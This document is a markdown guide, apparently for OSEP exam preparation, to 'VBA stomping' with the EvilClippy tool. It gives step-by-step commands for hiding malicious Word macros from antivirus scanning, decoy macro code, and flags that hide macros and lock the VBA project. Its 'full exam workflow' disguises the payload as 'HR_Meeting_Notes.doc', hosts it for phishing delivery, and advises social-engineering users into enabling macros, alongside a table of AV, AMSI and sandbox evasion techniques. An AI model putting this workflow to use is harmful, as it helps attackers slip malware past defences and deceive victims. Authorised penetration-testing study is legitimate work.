# VBA Stomping with EvilClippy — Complete Guide

## What is VBA Stomping?

When you save a VBA macro in a Word document, Office stores **two copies** of your code:

1. **VBA Source Code** — Human-readable text (what you see in the VBA editor)
2. **P-Code** — Pre-compiled bytecode that Office actually executes

Most AV/EDR tools scan the **VBA source code** for malicious patterns. But Office doesn't need the source code to run macros — it uses the **p-code**.

**VBA Stomping** = Remove/replace the source code while keeping the p-code intact.

Result: AV sees innocent (or empty) source code, but Office still executes your malicious p-code.

---

## How It Works

```
BEFORE STOMPING:
┌─────────────────────────────┐
│  Word Document (.doc)       │
│  ┌───────────────────────┐  │
│  │ VBA Source: MALICIOUS  │ ← AV scans this → DETECTED
│  │ P-Code:    MALICIOUS   │ ← Office runs this
│  └───────────────────────┘  │
└─────────────────────────────┘

AFTER STOMPING:
┌─────────────────────────────┐
│  Word Document (.doc)       │
│  ┌───────────────────────┐  │
│  │ VBA Source: BENIGN     │ ← AV scans this → CLEAN!
│  │ P-Code:    MALICIOUS   │ ← Office still runs this → PAYLOAD EXECUTES
│  └───────────────────────┘  │
└─────────────────────────────┘
```

---

## Tool: EvilClippy

EvilClippy is a .NET tool that manipulates VBA in Office documents.

### Installation on Kali

```bash
# Step 1: Install Mono (.NET runtime for Linux)
sudo apt update && sudo apt install -y mono-complete

# Step 2: Clone EvilClippy
cd ~/tools
git clone https://github.com/outflanknl/EvilClippy.git
cd EvilClippy

# Step 3: Compile
mcs /reference:OpenMcdf.dll,System.IO.Compression.FileSystem.dll \
    /out:EvilClippy.exe *.cs

# Verify it compiled
ls -la EvilClippy.exe
```

### Installation on Windows (Alternative)

```powershell
# Clone repo
git clone https://github.com/outflanknl/EvilClippy.git
cd EvilClippy

# Open EvilClippy.sln in Visual Studio → Build → Release
# Or compile with csc:
csc.exe /reference:OpenMcdf.dll,System.IO.Compression.FileSystem.dll /out:EvilClippy.exe *.cs
```

---

## VBA Stomping Workflow

### Step 1: Create Your Malicious Document

1. Open Word → create a new `.doc` file (Word 97-2003 format)
2. Alt+F11 → open VBA editor
3. Paste your macro (e.g., `vba_runner_wmi_dechain.vba`) into `ThisDocument`
4. Save as `payload.doc`
5. Close Word completely

**CRITICAL:** The document MUST be `.doc` (OLE format), NOT `.docx` (XML format).
VBA stomping only works on `.doc` files because `.docx` doesn't store p-code.

### Step 2: Create a Benign "Decoy" VBA File

Create a text file called `benign.vba` with innocent-looking code:

```vba
Sub AutoOpen()
    MsgBox "This document has been updated. Please enable editing."
End Sub

Sub Document_Open()
    MsgBox "This document has been updated. Please enable editing."
End Sub
```

This is what AV will see instead of your actual payload.

### Step 3: Stomp the VBA Source Code

```bash
# On Kali with Mono:
mono EvilClippy.exe -s benign.vba payload.doc

# On Windows:
EvilClippy.exe -s benign.vba payload.doc

# Output: payload_EvilClippy.doc (stomped version)
```

The `-s` flag replaces the VBA source code with the contents of `benign.vba`,
while preserving the original p-code that actually runs.

### Step 4: Verify the Stomp Worked

Open the stomped document in Word → Alt+F11 → you should see the **benign** code.
But when you close the editor and reopen the document (with macros enabled),
the **original malicious p-code** executes.

---

## Important Limitations

### Office Version Matching

P-code is compiled for a **specific Office version**. The stomped document will only execute correctly if the target's Office version matches the one used to create it.

| Created on Office | Works on Office | Works? |
|-------------------|----------------|--------|
| 2019 (32-bit)     | 2019 (32-bit)  | ✅ Yes |
| 2019 (32-bit)     | 2021 (64-bit)  | ❌ No  |
| 2016 (64-bit)     | 2016 (64-bit)  | ✅ Yes |
| 2016 (64-bit)     | 2019 (64-bit)  | ❌ No  |

**For OSEP:** Find out the target's Office version during recon, then create the document on a matching version.

### How to Check Target Office Version

```powershell
# On target (if you have access):
(Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Office\ClickToRun\Configuration").VersionToReport

# Or check running processes:
Get-Process WINWORD | Select-Object Path
# Then check the exe properties for version
```

---

## Other EvilClippy Features

### Hide VBA Macros from the VBA Editor

```bash
# -g flag hides macros (user can't see them even in Alt+F11)
mono EvilClippy.exe -g payload.doc
```

This sets a flag that makes the VBA project appear locked/unviewable.
Users who try to view macros see nothing.

### Set a Fake VBA Project Locked Password

```bash
# -r flag randomizes the VBA project password
mono EvilClippy.exe -r payload.doc
```

If someone tries to view the VBA project, they'll be prompted for a password.

### Combine Multiple Flags

```bash
# Stomp source + hide from editor + random password
mono EvilClippy.exe -s benign.vba -g -r payload.doc
```

---

## Full Exam Workflow: Document Creation to Delivery

```bash
# ═══════════════════════════════════════════
# ON WINDOWS (matching target Office version)
# ═══════════════════════════════════════════

# 1. Open Word → Alt+F11 → paste vba_runner_wmi_dechain.vba
# 2. Save as payload.doc (Word 97-2003 format)
# 3. Close Word

# ═══════════════════════════════════════════
# ON KALI (or same Windows box)
# ═══════════════════════════════════════════

# 4. Create benign decoy code
cat > benign.vba << 'EOF'
Sub AutoOpen()
    MsgBox "Document updated successfully."
End Sub
Sub Document_Open()
    MsgBox "Document updated successfully."
End Sub
EOF

# 5. Stomp the VBA source code
mono ~/tools/EvilClippy/EvilClippy.exe -s benign.vba -g payload.doc

# 6. Rename output
mv payload_EvilClippy.doc HR_Meeting_Notes.doc

# 7. Host for delivery
python3 -m http.server 80

# Or deliver via phishing email (reference: Session on Calendar Phishing)
```

---

## Alternative: VBA Stomping Without EvilClippy

If EvilClippy won't compile or isn't available, you can manually stomp using `oletools`:

```bash
# Install oletools
pip install oletools --break-system-packages

# Analyze a document's VBA
olevba payload.doc

# You can also use olevba to extract the p-code for analysis
# But manual stomping requires hex editing — EvilClippy is far easier
```

---

## Detection Evasion Summary

| Technique | What It Evades | Used In |
|-----------|---------------|---------|
| VBA Stomping | Static AV scanning of VBA source | EvilClippy `-s` |
| Module hiding | Manual VBA editor inspection | EvilClippy `-g` |
| Project password | Casual analysis of macros | EvilClippy `-r` |
| WMI dechaining | Parent-child process detection | `vba_runner_wmi_dechain.vba` |
| AES encryption | Shellcode pattern detection | `vba_runner_aes.vba` |
| Sandbox evasion | Automated sandbox analysis | Sleep check, doc name check |
| AMSI bypass | PowerShell content scanning | Built into all cradles |

**Best combo for exam:** WMI dechain macro + VBA stomping + AES encrypted cradle

---

## Troubleshooting

| Problem | Cause | Fix |
|---------|-------|-----|
| EvilClippy: "mono not found" | Mono not installed | `sudo apt install mono-complete` |
| EvilClippy compile fails | Missing OpenMcdf.dll | Ensure you're in the EvilClippy directory |
| Stomped doc doesn't execute | Office version mismatch | Create doc on matching Office version |
| Stomped doc shows error | P-code corrupted | Re-create from scratch, ensure `.doc` not `.docx` |
| AV still detects | Behavioral detection (not static) | Combine with WMI dechain + sleep evasion |
| "Macros disabled" prompt | Office security settings | Social engineer the user to click "Enable Content" |
